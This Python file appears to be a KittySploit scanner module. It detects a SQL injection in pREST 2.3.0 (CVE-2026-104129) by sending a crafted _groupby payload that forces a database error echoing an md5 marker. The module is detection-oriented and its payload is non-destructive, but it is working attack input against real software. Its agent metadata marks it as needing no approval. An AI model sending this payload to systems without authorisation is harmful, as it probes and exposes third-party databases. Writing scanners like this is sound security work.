#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""pREST 2.3.0 SQL injection via _groupby (CVE-2026-104129)."""

from __future__ import annotations

import hashlib
import re
import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "pREST CVE-2026-104129 SQL injection detect",
        "description": (
            "Detects CVE-2026-104129: error-based SQLi in _groupby on "
            "information_schema/tables returns md5 oracle in JSON error."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-104129",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-104129"],
        "tags": ["web", "scanner", "prest", "sqli", "cve-2026-104129"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals", "exploit_paths"],
        },
    }

    def _database_name(self) -> str | None:
        r = self.http_request(
            "GET",
            "/databases",
            headers={"Accept": "application/json"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            return None
        body = r.text or ""
        if not body.startswith('[{"datname":'):
            return None
        m = re.search(r'"datname"\s*:\s*"([A-Za-z0-9_-]+)"', body)
        return m.group(1) if m else None

    def run(self):
        db = self._database_name()
        if not db:
            return False
        marker = secrets.token_hex(6)
        digest = hashlib.md5(marker.encode()).hexdigest()
        path = (
            f"/{db}/information_schema/tables"
            f"?_count=*&_groupby=abs((SELECT%20CAST(md5('{marker}')%20AS%20int)))"
        )
        r = self.http_request(
            "GET",
            path,
            headers={"Accept": "application/json"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 400:
            return False
        body = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "application/json" not in ct:
            return False
        if "invalid input syntax for type integer" not in body or digest not in body:
            return False
        self.set_info(
            severity="critical",
            cve="CVE-2026-104129",
            reason="pREST _groupby SQL injection error oracle matched",
            database=db,
            confidence="high",
        )
        return True